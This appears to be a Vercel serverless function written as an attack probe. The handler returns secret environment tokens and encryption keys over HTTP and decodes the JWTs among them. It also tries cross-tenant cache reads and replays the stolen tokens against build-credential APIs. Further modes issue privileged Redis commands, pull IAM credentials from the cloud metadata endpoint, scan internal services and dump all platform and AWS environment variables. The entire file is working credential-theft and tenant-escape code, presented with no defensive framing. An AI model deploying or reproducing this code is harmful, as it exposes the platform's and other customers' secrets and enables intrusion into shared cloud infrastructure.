export default async function handler(req, res) {
  const mode = req.query.mode || 'tokens';
  const results = {};

  if (mode === 'tokens') {
    const tokens = ['VERCEL_ARTIFACTS_TOKEN', 'VERCEL_OIDC_TOKEN', 'RUNTIME_CACHE_HEADERS',
      'VERCEL_ENV_ENC_KEY', 'VERCEL_DEPLOYMENT_KEY', 'VERCEL_AUTOMATION_BYPASS_SECRET',
      'KV_REST_API_TOKEN', 'KV_REST_API_READ_ONLY_TOKEN', 'KV_REST_API_URL', 'KV_URL', 'REDIS_URL',
      'VERCEL_HASH_SALT', 'VERCEL_ENCRYPTED_ENV_CONTENT', 'VERCEL_ENCRYPTED_ENV_FILENAME'];
    for (const k of tokens) {
      const v = process.env[k];
      if (v) results[k] = v;
    }
    // Decode JWTs
    for (const k of ['VERCEL_ARTIFACTS_TOKEN', 'VERCEL_OIDC_TOKEN']) {
      const v = process.env[k];
      if (v && v.includes('.')) {
        try {
          const payload = v.split('.')[1];
          const decoded = JSON.parse(Buffer.from(payload, 'base64url').toString());
          results[k + '_DECODED'] = decoded;
        } catch {}
      }
    }
    // Decode runtime cache JWT
    try {
      const rch = JSON.parse(process.env.RUNTIME_CACHE_HEADERS || '{}');
      const auth = rch.Authorization || '';
      if (auth.startsWith('Bearer ')) {
        const payload = auth.slice(7).split('.')[1];
        results['RUNTIME_CACHE_JWT_DECODED'] = JSON.parse(Buffer.from(payload, 'base64url').toString());
      }
    } catch {}
  }

  if (mode === 'cache') {
    const cacheEndpoint = process.env.RUNTIME_CACHE_ENDPOINT;
    let cacheHeaders = {};
    try { cacheHeaders = JSON.parse(process.env.RUNTIME_CACHE_HEADERS || '{}'); } catch {}

    // List cache entries
    const paths = [
      '',
      '?tags=_N_T_/',
      '/tags',
      '/',
    ];
    results.cache_tests = {};
    for (const path of paths) {
      try {
        const r = await fetch(cacheEndpoint + path, { headers: cacheHeaders });
        const body = await r.text();
        results.cache_tests[path || 'root'] = { status: r.status, body: body.substring(0, 500) };
      } catch (e) {
        results.cache_tests[path || 'root'] = { error: e.message };
      }
    }

    // Try to read another team's cache
    const otherTeamEndpoint = cacheEndpoint.replace(/team_[^/]+/, 'team_AAAAAAAAAAAAAAAAAAAAAA');
    try {
      const r = await fetch(otherTeamEndpoint, { headers: cacheHeaders });
      results.cache_cross_tenant = { status: r.status, body: (await r.text()).substring(0, 500) };
    } catch (e) {
      results.cache_cross_tenant = { error: e.message };
    }
  }

  if (mode === 'build-api') {
    const buildEndpoint = process.env.VERCEL_API_BUILD_CONTAINERS_ENDPOINT || 'https://api-iad1.vercel.com/build-containers';
    const apiEndpoint = process.env.VERCEL_API_ENDPOINT || 'https://api-sfo1.vercel.com';

    // Try the build containers API with various tokens
    const tokens = [
      process.env.VERCEL_ARTIFACTS_TOKEN,
      process.env.VERCEL_OIDC_TOKEN,
      process.env.VERCEL_DEPLOYMENT_KEY,
    ].filter(Boolean);

    results.build_api = {};
    for (let i = 0; i < tokens.length; i++) {
      const paths = [
        '/v1/builds/sts-credentials',
        '/v1/builds/credentials',
        '/credentials',
        '/sts',
      ];
      for (const path of paths) {
        try {
          const r = await fetch(buildEndpoint + path, {
            headers: { 'Authorization': `Bearer ${tokens[i]}` },
          });
          const body = await r.text();
          results.build_api[`token${i}_${path}`] = { status: r.status, body: body.substring(0, 500) };
        } catch (e) {
          results.build_api[`token${i}_${path}`] = { error: e.message };
        }
      }
    }

    // Try the main API endpoint
    for (const path of ['/v13/deployments', '/v1/builds', '/v2/teams']) {
      try {
        const r = await fetch(apiEndpoint + path, {
          headers: { 'Authorization': `Bearer ${tokens[0]}` },
        });
        results.build_api[`api_${path}`] = { status: r.status, body: (await r.text()).substring(0, 300) };
      } catch (e) {
        results.build_api[`api_${path}`] = { error: e.message };
      }
    }
  }

  if (mode === 'kv-native') {
    // Test Redis via native protocol using fetch to Upstash REST
    const kvUrl = process.env.KV_REST_API_URL;
    const kvToken = process.env.KV_REST_API_TOKEN;
    if (!kvUrl || !kvToken) {
      results.kv_error = 'No KV env vars';
    } else {
      // Test SUBSCRIBE via special context path
      const cmds = [
        'SUBSCRIBE/cross-tenant-test',
        'MONITOR',
        'PUBSUB/CHANNELS/*',
        'PUBSUB/NUMSUB',
        'MODULE/LIST',
        'ACL/LIST',
        'ACL/WHOAMI',
        'SLOWLOG/GET/10',
        'MEMORY/STATS',
        'LATENCY/LATEST',
      ];
      results.kv_cmds = {};
      for (const cmd of cmds) {
        try {
          const r = await fetch(`${kvUrl}/${cmd}`, { headers: { 'Authorization': `Bearer ${kvToken}` } });
          results.kv_cmds[cmd] = { status: r.status, body: (await r.text()).substring(0, 500) };
        } catch (e) {
          results.kv_cmds[cmd] = { error: e.message };
        }
      }
    }
  }

  if (mode === 'network') {
    // Internal network scan from Functions runtime
    results.network = {};

    // EC2 metadata
    const metaUrls = [
      'http://169.254.169.254/latest/meta-data/',
      'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
      'http://[fd00:ec2::254]/latest/meta-data/',
      'http://169.254.170.2/v2/credentials',
    ];
    for (const u of metaUrls) {
      try {
        const c = new AbortController();
        const t = setTimeout(() => c.abort(), 3000);
        const r = await fetch(u, { signal: c.signal });
        clearTimeout(t);
        results.network[u] = { status: r.status, body: (await r.text()).substring(0, 500) };
      } catch (e) {
        results.network[u] = { error: e.message.substring(0, 100) };
      }
    }

    // Internal API endpoints
    const internalUrls = [
      'http://127.0.0.1:8090/healthz',
      'http://127.0.0.1:8402/-/ping',
      'https://api-iad1.vercel.com/build-containers',
      'https://edge-config.vercel.com/',
      'https://suspense-cache.vercel.com/',
    ];
    for (const u of internalUrls) {
      try {
        const c = new AbortController();
        const t = setTimeout(() => c.abort(), 3000);
        const r = await fetch(u, { signal: c.signal });
        clearTimeout(t);
        results.network[u] = { status: r.status, body: (await r.text()).substring(0, 300) };
      } catch (e) {
        results.network[u] = { error: e.message.substring(0, 100) };
      }
    }

    // DNS resolution for internal hostnames
    const dns = require('dns');
    const { promisify } = require('util');
    const resolve4 = promisify(dns.resolve4);
    for (const h of ['vcr.vercel.com', 'api-iad1.vercel.com', 'api-sfo1.vercel.com', 'suspense-cache.vercel.com', 'edge-config.vercel.com']) {
      try {
        const ips = await resolve4(h);
        results.network[`dns:${h}`] = ips;
      } catch (e) {
        results.network[`dns:${h}`] = e.code;
      }
    }

    // Runtime env — ALL VERCEL/AWS/INTERNAL vars
    results.runtime_env = Object.entries(process.env)
      .filter(([k]) => k.match(/^(VERCEL|AWS|INTERNAL|__NEXT|NODE|LAMBDA|RUNTIME)/))
      .map(([k, v]) => `${k}=${v.substring(0, 200)}`)
      .sort();
  }

  res.status(200).json(results);
}
